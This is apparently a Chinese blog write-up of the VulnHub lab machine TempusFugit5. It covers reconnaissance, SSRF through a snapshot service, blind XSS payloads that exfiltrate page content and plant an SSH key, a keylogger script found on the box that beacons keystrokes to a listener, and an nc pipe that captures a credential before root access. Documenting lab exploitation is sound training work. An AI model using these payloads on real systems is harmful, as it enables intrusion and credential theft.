+++
date = '2026-12-07T16:52:45+08:00'
draft = false
title = '[VulnHub靶机]TempusFugit5渗透记录'
tags = ['渗透','Vulnhub','内网渗透']
categories = ["靶机渗透"]
+++

## 主机发现&端口扫描

攻击机IP: 10.10.10.3  
靶机IP: 10.10.10.33

```shell
┌──(kali㉿kali)-[~/TempusFugit5]
└─$ sudo arp-scan -l
Interface: eth0, type: EN10MB, MAC: 00:0c:29:5f:ca:d5, IPv4: 10.10.10.3
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
10.10.10.1      00:50:56:c0:00:08       VMware, Inc.
10.10.10.2      00:50:56:fc:41:2a       VMware, Inc.
10.10.10.33     00:0c:29:78:4e:04       VMware, Inc.
10.10.10.254    00:50:56:f8:1d:31       VMware, Inc.

4 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 2.036 seconds (125.74 hosts/sec). 4 responded
```

探测开放端口, 只有80

```shell
┌──(kali㉿kali)-[~/TempusFugit5]
└─$ nmap -sT --min-rate 10000 -p- 10.10.10.33                               
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-07 16:57 +0800
Nmap scan report for 10.10.10.33
Host is up (0.0011s latency).
Not shown: 65534 closed tcp ports (conn-refused)
PORT   STATE SERVICE
80/tcp open  http
MAC Address: 00:0C:29:78:4E:04 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 1.99 seconds
```

详细扫描

```shell
┌──(kali㉿kali)-[~/TempusFugit5]
└─$ nmap -sT -sV -sC -O -p80 10.10.10.33     
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-07 16:57 +0800
Nmap scan report for 10.10.10.33
Host is up (0.0011s latency).

PORT   STATE SERVICE VERSION
80/tcp open  http    nginx
|_http-title: Welcome to nginx!
MAC Address: 00:0C:29:78:4E:04 (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Aggressive OS guesses: OpenWrt 21.02 (Linux 5.4) (97%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (97%), Linux 4.15 - 5.19 (97%), Linux 6.0 (96%), Linux 4.19 (96%), Linux 5.0 - 5.14 (95%), Linux 5.4 - 5.10 (94%), Linux 2.6.32 (94%), Linux 4.15 (94%), Linux 5.14 - 6.8 (94%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 10.39 seconds
```

漏洞扫描

```shell
┌──(kali㉿kali)-[~/TempusFugit5]
└─$ sudo nmap --script=vuln -p80 10.10.10.33                                
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-07 16:58 +0800
Nmap scan report for 10.10.10.33
Host is up (0.0023s latency).

PORT   STATE SERVICE
80/tcp open  http
| http-vuln-cve2011-3192: 
|   VULNERABLE:
|   Apache byterange filter DoS
|     State: VULNERABLE
|     IDs:  CVE:CVE-2011-3192  BID:49303
|       The Apache web server is vulnerable to a denial of service attack when numerous
|       overlapping byte ranges are requested.
|     Disclosure date: 2011-08-19
|     References:
|       https://www.tenable.com/plugins/nessus/55976
|       https://seclists.org/fulldisclosure/2011/Aug/175
|       https://www.securityfocus.com/bid/49303
|_      https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2011-3192
|_http-dombased-xss: Couldn't find any DOM based XSS.
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
|_http-csrf: Couldn't find any CSRF vulnerabilities.
MAC Address: 00:0C:29:78:4E:04 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 73.20 seconds
```

## Web渗透

### VHOST爆破

访问80端口, 是nginx初始页面, 有一个邮箱`admin@mofo.org`

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/80%E7%AB%AF%E5%8F%A3.avif)

目录爆破, 一无所获

```shell
┌──(kali㉿kali)-[~/TempusFugit5]                                     
└─$ gobuster dir -u http://10.10.10.33/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,zip,sql,bak,gz,html.htm
===============================================================      
Gobuster v3.8.2                                                                                                                            
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)                                                                              
===============================================================                                                                            
[+] Url:                     http://10.10.10.33/
[+] Method:                  GET                                                                                                           
[+] Threads:                 10                                      
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Extensions:              gz,html.htm,php,txt,zip,sql,bak
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
Progress: 1764464 / 1764464 (100.00%)
===============================================================
Finished
===============================================================
```

尝试爆破虚拟主机, 发现了一些可疑域名

```shell
┌──(kali㉿kali)-[/usr/share/wordlists]
└─$ gobuster vhost -u 10.10.10.33 --domain mofo.org --append-domain -w /usr/share/wordlists/subdomains-top1million-110000.txt
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                       http://10.10.10.33
[+] Method:                    GET
[+] Threads:                   10
[+] Wordlist:                  /usr/share/wordlists/subdomains-top1million-110000.txt
[+] User Agent:                gobuster/3.8.2
[+] Timeout:                   10s
[+] Append Domain:             true
[+] Exclude Hostname Length:   false
===============================================================
Starting gobuster in VHOST enumeration mode
===============================================================
admin.mofo.org Status: 403 [Size: 151]
www.mofo.org Status: 200 [Size: 5730]
snap.mofo.org Status: 200 [Size: 1143]
po\197\161ta.mofo.org Status: 400 [Size: 166]
Progress: 110000 / 110000 (100.00%)
===============================================================
Finished
===============================================================
```

修改攻击机hosts文件

```text
10.10.10.33     mofo.org www.mofo.org admin.mofo.org snap.mofo.org
```

### www子域探索

访问域名`mofo.org`, 自动重定向到`www.mofo.org`

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/www.png)

目录爆破, 发现admin和一些说明文件

```shell
[19:10:35] 200 -    9KB - /admin
[19:11:11] 200 -   77KB - /CHANGELOG.md
[19:11:18] 200 -    6KB - /CONTRIBUTING.md                                         
[19:11:36] 200 -    6KB - /forgot_password.html                                    
[19:11:36] 200 -    6KB - /forgot_password.htm                                     
[19:11:42] 200 -    6KB - /home                                                    
[19:11:42] 200 -    6KB - /home.html
[19:11:42] 200 -    6KB - /home.htm
[19:12:20] 200 -   15KB - /README.md                                               
[19:12:23] 200 -   197B - /robots.txt                                              
[19:12:26] 200 -    5KB - /security
[19:12:26] 200 -    5KB - /security.txt
[19:12:26] 200 -    5KB - /security.xml
[19:12:46] 200 -   44KB - /vendor/composer/installed.json                         
[19:12:46] 200 -    1KB - /vendor/composer/LICENSE
```

根据CHANGELOG.md可知当前使用的是GravCMS v1.1.16

```text
# v1.1.16
## 02/10/2017

1. [](#new)
    * Exposed the Pages cache ID for use by plugins (e.g. Form) via `Pages::getPagesCacheId()`
    * Added `Languages::resetFallbackPageExtensions()` regarding [#1276](https://github.com/getgrav/grav/pull/1276)
1. [](#improved)
    * Allowed CLI to use non-volatile cache drivers for better integration with CLI and Web caches
    * Added Gantry5-compatible query information to Caddy configuration
    * Added some missing docblocks and type-hints
    * Various code cleanups (return types, missing variables in doclbocks, etc.)
1. [](#bugfix)
    * Fix blueprints slug validation [https://github.com/getgrav/grav-plugin-admin/issues/955](https://github.com/getgrav/grav-plugin-admin/issues/955)
```

访问/admin, 尝试一些弱口令和SQL注入载荷, 没有成功

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/admin.png)

### snap子域探索

访问`snap.mofo.org`, 有一个提示框, 应该是让我们输入网址然后拍摄快照

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/snap.png)

输入百度网址, 发现确实拍下了页面, 不过无法显示中文字符

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/%E6%8B%8D%E6%91%84%E7%99%BE%E5%BA%A6.png)

那能不能拍摄admin子域名? 输入`http://admin.mofo.org/`, 发现成功获得admin子域名页面图片

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/%E6%8B%8D%E6%91%84admin.png)

尝试拍摄`http://admin.mofo.org/key`, 成功进入key页面

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/%E6%8B%8D%E6%91%84key.png)

拍摄staff页面, 发现现在有一名叫`Ben Dover`的员工在线, 连接到了IP`192.168.150.1`

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/%E6%8B%8D%E6%91%84staff.png)

拍摄logs页面

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/%E6%8B%8D%E6%91%84logs.png)

拍摄`192.168.150.1`, 是我们最开始看到的Nginx默认页

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/%E6%8B%8D%E6%91%84%E5%9C%A8%E7%BA%BFIP.png)

### XSS盲打

点击右上角的support, 发现可以提交表单

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/support.png)

填写表单并提交, 能成功提交, 但无法查看已提交表单

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/%E8%BE%93%E5%85%A5%E8%A1%A8%E5%8D%95.png)

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/%E6%8F%90%E4%BA%A4%E8%A1%A8%E5%8D%95.png)

抓包support, 发现有4个参数

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/%E6%8A%93%E5%8C%85support.png)

修改`_csrf`参数, 发现可以正常提交, 说明目标没有做校验

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/CSRF%E5%AD%97%E6%AE%B5%E6%97%A0%E6%A0%A1%E9%AA%8C.png)

攻击机开启监听, 将三个(email有校验)参数改为XSS Payload, 等待后发现`_csrf`参数最终会被执行

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/XSS%E7%9B%B2%E6%89%93%E6%B5%8B%E8%AF%95.png)

```shell
┌──(kali㉿kali)-[~/TempusFugit5]
└─$ python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
10.10.10.33 - - [08/Dec/2026 20:37:18] code 404, message File not found
10.10.10.33 - - [08/Dec/2026 20:37:18] "GET /test-3 HTTP/1.1" 404 -
```

我们可以通过XSS利用管理员会话上传我们自己的SSH Key并启动SSH服务, 得到立足点  
首先生成我们自己的SSH Key

```shell
ssh-keygen -t rsa -b 4096  -C "ctorres" -f ./id_rsa
```

尝试获取admin页面源码, 等了半天都没有返回, 应该是被跨域规则拦截了

```html
<img src=x onerror="fetch('http://admin.mofo.org/').then(res=>{return res.text()}).then(html=>{fetch('http://10.10.10.3:8000/'+encodeURIComponent(html))});">
```

直接盲打, 根据Key页面快照猜测, 应该提交`file`和`Submit`两个字段, 先写出javascript代码

```javascript
var fd=new FormData();
var key="ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAACAQCPe56oRx1AwRmindfxHG2kWsHyxg77yeiGD/E7iJb1yikgaOwghGxSyTNosZpFOoWiUdk6DOW/ReYxYJDg8SrgUQDT808wRAyn7+y5SN6wNg2RuAilNYKduvGVlnuDabKGxDAmCbWGEotm3nVSw6IaHeAqQlr/TrfEe/I2gooWt6HES2muuaF2Gza4ZcFjIxp36HbkPQzq3HuhjMfEjXSYMFfA0GdmsO3K9u82PDVU/W1NsCo7jMfkzCksb1qiWW9Q8fUM+WAZi5wP64LhIZewVLuHWl0BuRG78pIUS2i3epdUDPrebigPQ7OnNoIwtcMyjr3ECGGnYtVSGLChOvLS4T+ukoRNrSrC3//x+XpZPQ57QKjJ9S248f4gn2/pWdy6RHx6iu3OFcMUYf3D6rhvaDhFFuNsNtWORfsgiOdKJAY0wq00ehmpgi31jDAyLd5rK6eH5XCIQfTNrsGPQfuO7a2YxvaZtdik+3ETNRAl++uazclk0Og/8WUrPl58dH8y325jpUffa3goFAwu6zVG4XUr17q/HEtxY8PIlaejGu2z4ozslJJmdzyEEqVTei+bttQH12kxY3W4hzbui6tPt127L5FUYIMDGsWWwGXF2TBmo6YhQ9tykX0cHSINDi4Whlz1lXqwYGOcYQ77kheCcYd1DS53xSp+s0kTff/+5Q== ctorres";
var fileBlob=new Blob([key],{type:'application/octet-stream'});
fd.append('file',fileBlob,'id_rsa.pub');
fd.append('Submit','Submit');
fetch('http://admin.mofo.org/key',{method:'POST',body:fd});
```

压缩成一行并进行URL编码

```html
<script>var+fd=new+FormData();var+key="ssh-rsa+AAAAB3NzaC1yc2EAAAADAQABAAACAQCPe56oRx1AwRmindfxHG2kWsHyxg77yeiGD/E7iJb1yikgaOwghGxSyTNosZpFOoWiUdk6DOW/ReYxYJDg8SrgUQDT808wRAyn7%2by5SN6wNg2RuAilNYKduvGVlnuDabKGxDAmCbWGEotm3nVSw6IaHeAqQlr/TrfEe/I2gooWt6HES2muuaF2Gza4ZcFjIxp36HbkPQzq3HuhjMfEjXSYMFfA0GdmsO3K9u82PDVU/W1NsCo7jMfkzCksb1qiWW9Q8fUM%2bWAZi5wP64LhIZewVLuHWl0BuRG78pIUS2i3epdUDPrebigPQ7OnNoIwtcMyjr3ECGGnYtVSGLChOvLS4T%2bukoRNrSrC3//x%2bXpZPQ57QKjJ9S248f4gn2/pWdy6RHx6iu3OFcMUYf3D6rhvaDhFFuNsNtWORfsgiOdKJAY0wq00ehmpgi31jDAyLd5rK6eH5XCIQfTNrsGPQfuO7a2YxvaZtdik%2b3ETNRAl%2b%2buazclk0Og/8WUrPl58dH8y325jpUffa3goFAwu6zVG4XUr17q/HEtxY8PIlaejGu2z4ozslJJmdzyEEqVTei%2bbttQH12kxY3W4hzbui6tPt127L5FUYIMDGsWWwGXF2TBmo6YhQ9tykX0cHSINDi4Whlz1lXqwYGOcYQ77kheCcYd1DS53xSp%2bs0kTff/%2b5Q%3d%3d+ctorres";var+fileBlob=new+Blob([key],{type:'application/octet-stream'});fd.append('file',fileBlob,'id_rsa.pub');fd.append('Submit','Submit');fetch('http://admin.mofo.org/key',{method:'POST',body:fd});</script>
```

发送请求后等待一段时间, 重新拍摄admin首页快照, 发现成功上传

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/%E6%88%90%E5%8A%9F%E4%B8%8A%E4%BC%A0sshkey.png)

现在尝试启用SSH服务

```html
<script>fetch('http://admin.mofo.org/',{method:'POST',body:'Submit=Enable+SSH',headers:{'Content-Type':'application/x-www-form-urlencoded'}});</script>
```

提交后等待一段时间, 重新拍摄快照, 发现成功开启SSH服务

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/%E5%90%AF%E5%8A%A8SSH.png)

使用nmap扫描22端口, 没有发现开启

```shell
┌──(kali㉿kali)-[~/TempusFugit5]
└─$ nmap -sT -Pn -p22 10.10.10.33
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-10 19:49 +0800
Nmap scan report for mofo.org (10.10.10.33)
Host is up (0.00036s latency).

PORT   STATE  SERVICE
22/tcp closed ssh

Nmap done: 1 IP address (1 host up) scanned in 0.02 seconds
```

进行全端口扫描, 发现出现了2222端口, 它应该就是SSH了

```shell
┌──(kali㉿kali)-[~/TempusFugit5]
└─$ nmap -sT -Pn -p- 10.10.10.33
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-10 19:49 +0800
Nmap scan report for mofo.org (10.10.10.33)
Host is up (0.00045s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT     STATE SERVICE
80/tcp   open  http
2222/tcp open  EtherNetIP-1

Nmap done: 1 IP address (1 host up) scanned in 1.23 seconds
```

使用用户名`ctorres`和私钥登录SSH, 却提示用户不可用

```shell
┌──(kali㉿kali)-[~/TempusFugit5]
└─$ ssh -i id_rsa ctorres@10.10.10.33 -p2222      
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html






___________                                         ___________                .__   __   
\__    ___/  ____    _____  ______   __ __   ______ \_   _____/ __ __    ____  |__|_/  |_ 
  |    |   _/ __ \  /     \ \____ \ |  |  \ /  ___/  |    __)  |  |  \  / ___\ |  |\   __\
  |    |   \  ___/ |  Y Y  \|  |_> >|  |  / \___ \   |     \   |  |  / / /_/  >|  | |  |  
  |____|    \___  >|__|_|  /|   __/ |____/ /____  >  \___  /   |____/  \___  / |__| |__|  
                \/       \/ |__|                \/       \/           /_____/             
 
Interactive logins are disabled on this stepping stone...











This account is not available

Connection to 10.10.10.33 closed.
```

因为之前的staff页面中员工连接的IP实际上是192.168.150.1, 所以靶机可能是个跳板机, 尝试通过跳板机连接真正的服务器

```shell
┌──(kali㉿kali)-[~/TempusFugit5]                                                   
└─$ ssh -i id_rsa -J ctorres@10.10.10.33:2222 ctorres@192.168.150.1                
** WARNING: connection is not using a post-quantum key exchange algorithm.         
** This session may be vulnerable to "store now, decrypt later" attacks.           
** The server may need to be upgraded. See https://openssh.com/pq.html             
ctorres@10.10.10.33: Permission denied (publickey,keyboard-interactive).           
Connection closed by UNKNOWN port 65535
```

查看详细日志, 发现ssh试图从~/.ssh/目录中查找私钥, 将私钥复制过去再重新登录

```text
debug1: Trying private key: /home/kali/.ssh/id_rsa
debug1: Trying private key: /home/kali/.ssh/id_ecdsa
debug1: Trying private key: /home/kali/.ssh/id_ecdsa_sk
debug1: Trying private key: /home/kali/.ssh/id_ed25519
debug1: Trying private key: /home/kali/.ssh/id_ed25519_sk
debug1: Trying private key: /home/kali/.ssh/id_mldsa44_ed25519
```

```shell
┌──(kali㉿kali)-[~/TempusFugit5]
└─$ cp id_rsa ~/.ssh

┌──(kali㉿kali)-[~/TempusFugit5]
└─$ ssh -i id_rsa -J ctorres@10.10.10.33:2222 ctorres@192.168.150.1
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
The authenticity of host '192.168.150.1 (<no hostip for proxy command>)' can't be established.
ED25519 key fingerprint is: SHA256:ckux48z+3cp/e1lnz3342IjeOEdqYgLWNFmB0zM53oE
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '192.168.150.1' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Linux TempusFugit5 4.19.0-8-amd64 #1 SMP Debian 4.19.98-1 (2020-01-26) x86_64
___________                                         ___________                .__   __   
\__    ___/  ____    _____  ______   __ __   ______ \_   _____/ __ __    ____  |__|_/  |_ 
  |    |   _/ __ \  /     \ \____ \ |  |  \ /  ___/  |    __)  |  |  \  / ___\ |  |\   __\
  |    |   \  ___/ |  Y Y  \|  |_> >|  |  / \___ \   |     \   |  |  / / /_/  >|  | |  |  
  |____|    \___  >|__|_|  /|   __/ |____/ /____  >  \___  /   |____/  \___  / |__| |__|  
                \/       \/ |__|                \/       \/           /_____/             

Here we go again...
__________________________________________________________________________________________



You have mail.
Last login: Mon Feb 24 21:58:13 2020 from 192.168.150.12
ctorres@TempusFugit5:~$
```

读取第一面flag user.txt

```shell
ctorres@TempusFugit5:~$ ls -lah
total 48K
drwxr-xr-x 6 ctorres ctorres 4.0K Feb 24  2020 .
drwxr-xr-x 4 root    root    4.0K Feb 20  2020 ..
lrwxrwxrwx 1 ctorres ctorres    9 Feb 20  2020 .bash_history -> /dev/null
-rw-r--r-- 1 ctorres ctorres  220 Feb 20  2020 .bash_logout
-rw-r--r-- 1 ctorres ctorres 3.5K Feb 20  2020 .bashrc
drwx------ 3 ctorres ctorres 4.0K Feb 21  2020 .gnupg
drwx------ 3 ctorres ctorres 4.0K Feb 24  2020 .local
drwx------ 2 ctorres ctorres 4.0K Feb 24  2020 Mail
-rw-r--r-- 1 ctorres ctorres  807 Feb 20  2020 .profile
-rw------- 1 ctorres ctorres 4.6K Feb 24  2020 sent
drwx------ 2 ctorres ctorres 4.0K Feb 22  2020 .ssh
-rwxrwx--- 1 ctorres ctorres  129 Feb 21  2020 user.txt
ctorres@TempusFugit5:~$ cat user.txt 
8b65b3ce27264a757c4a86571a9786217d855789028aa40d84cfc980adeb71de8bb1e75d882fec76fdcc3750d28e8245889d603d11345087e85d2c040baff6ae
```

## 权限提升

家目录中存在sent文件, 查看内容应该是邮件记录, UserAgent为`Mutt`

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/%E5%8F%91%E7%8E%B0mutt.png)

使用Mutt查看该邮件

```shell
ctorres@TempusFugit5:~$ mutt -Rf sent
```

阅读邮件可知, 系统管理员Hugh为了安全要禁用sudo, 而开发者Clee因为需要使用sudo安装Snap应用, 双方意见不合, 最后一封邮件中Clee似乎通过某种方式窃取了管理员的秘密

```text
Date: Mon, 24 Feb 2020 18:37:51 +0100                                                                                                      
From: Clee Torres <ctorres@TempusFugit5.mofo.org>                                                                                          
To: vlad@theimpaler.com                                                                                                                    
Subject: Pass                                                                                                                              
User-Agent: Mutt/1.10.1 (2018-07-13)                                                                                                       
                                                                                                                                           
Payload is added. Soon we will have all his secrets ;-)!
```

查看hosts文件, 发现pass子域名, 这与最后一封邮件的主题一致

```shell
ctorres@TempusFugit5:~$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       TempusFugit5.mofo.org   TempusFugit5
192.168.150.1   tempusfugit5.mofo.org
192.168.150.10  snap.mofo.org
192.168.150.11  www.mofo.org
192.168.150.13  surfer.mofo.org
192.168.150.15  pass.mofo.org
192.168.150.1   admin.mofo.org

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
```

使用ssh进行端口转发

```shell
┌──(kali㉿kali)-[~/TempusFugit5]
└─$ ssh -N -L 127.0.0.1:6767:192.168.150.15:80 -i id_rsa -J ctorres@10.10.10.33:2222 ctorres@192.168.150.1
```

访问发现是个登录面板

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/pass%E5%AD%90%E5%9F%9F.png)

在前端源码中发现下面的JS代码:

```javascript
    //<![CDATA[
    if (window.location.href.indexOf("page=") == -1 && (window.location.href.indexOf("otv=") == -1 && window.location.href.indexOf("action=") == -1)) {
        if (window.location.href.indexOf("session_over=true") == -1) {
            //location.replace("./index.php?page=items");
        } else {
            location.replace("./logout.php");
        }
    }
    //]]>
//payback is a Bitch, Hugh!
//I am gonna bleed you dry...
document.onkeypress = function logKey(k) { new Image().src='http://192.168.150.1:4444/keylog.php?key='+k.which; }
```

这是一个简易键盘记录器, 每当用户在该页面按下键盘时, 就会调用logKey()函数, 该函数会创建一个Image对象并将键盘的ascii码(k.which)拼接到URL中, 并将完整的URL赋予给Image对象的src属性, 这样就会立即向攻击者的服务器发送包含该键盘ASCII码的请求  
使用python占用Hugh的IP, 并将结果传输到攻击机

```shell
┌──(kali㉿kali)-[~/TempusFugit5]
└─$ nc -lp 1234 | tee keylog.txt

ctorres@TempusFugit5:~$ python3 -u -m http.server --bind 192.168.150.1 4444 2>&1 | nc 10.10.10.3 1234
```

等待一段时间, 可以得到键盘记录

```shell
┌──(kali㉿kali)-[~/TempusFugit5]
└─$ grep key keylog.txt           
192.168.150.10 - - [11/Dec/2026 10:30:03] "GET /keylog.php?key=104 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:03] "GET /keylog.php?key=106 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:03] "GET /keylog.php?key=97 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:03] "GET /keylog.php?key=110 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:04] "GET /keylog.php?key=117 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:04] "GET /keylog.php?key=115 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:04] "GET /keylog.php?key=105 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:04] "GET /keylog.php?key=115 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:04] "GET /keylog.php?key=72 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:04] "GET /keylog.php?key=105 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:04] "GET /keylog.php?key=53 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:04] "GET /keylog.php?key=67 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:04] "GET /keylog.php?key=109 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:04] "GET /keylog.php?key=104 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:05] "GET /keylog.php?key=75 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:05] "GET /keylog.php?key=78 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:05] "GET /keylog.php?key=108 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:05] "GET /keylog.php?key=57 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:05] "GET /keylog.php?key=84 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:05] "GET /keylog.php?key=114 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:05] "GET /keylog.php?key=48 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:05] "GET /keylog.php?key=118 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:05] "GET /keylog.php?key=86 HTTP/1.1" 404 -
192.168.150.10 - - [11/Dec/2026 10:30:05] "GET /keylog.php?key=66 HTTP/1.1" 404 -
```

使用awk提取所有的key值并转换为字符

```shell
┌──(kali㉿kali)-[~/TempusFugit5]
└─$ grep key keylog.txt | awk '{print $7}' | awk -F '=' '{printf "%c",$2}'
hjanusisHi5CmhKNl9Tr0vVB
```

这很有可能是用户名和密码, 最终使用用户名`hjanus`, 密码`isHi5CmhKNl9Tr0vVB`成功登录

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/%E7%99%BB%E5%BD%95pass.png)

页面自动跳转到了加密文件夹, 其中包含root密码`>,sdrXCaNaKj`

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/%E5%8F%91%E7%8E%B0root%E5%AF%86%E7%A0%81.png)

直接登录root用户

```shell
ctorres@TempusFugit5:~$ su root
Password: 
root@TempusFugit5:/home/ctorres# whoami;cd /root;ls -lah
root
total 60K
drwx------  9 root root 4.0K Feb 24  2020 .
drwxr-xr-x 18 root root 4.0K Feb 15  2020 ..
lrwxrwxrwx  1 root root    9 Feb 20  2020 .bash_history -> /dev/null
-rw-r--r--  1 root root  570 Jan 31  2010 .bashrc
drwxr-xr-x  2 root root 4.0K Dec 11 09:43 commands
drwx------  3 root root 4.0K Feb 23  2020 .config
drwx------  2 root root 4.0K Feb 15  2020 .docker
-rwxr-xr-x  1 root root  203 Feb 21  2020 do.sh
drwxr-xr-x  2 root root 4.0K Feb 15  2020 .electron
drwx------  3 root root 4.0K Feb 15  2020 .gnupg
drwxr-xr-x  3 root root 4.0K Feb 20  2020 .local
drwxr-xr-x  4 root root 4.0K Feb 15  2020 .npm
-rw-r--r--  1 root root  148 Aug 17  2015 .profile
-rwxr-xr-x  1 root root  532 Feb 24  2020 proof.sh
-rw-r--r--  1 root root   66 Feb 20  2020 .selected_editor
-rw-r--r--  1 root root  165 Feb 19  2020 .wget-hsts
```

运行proof.sh即可拿到最终flag

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/TempusFugit5/rootflag.png)
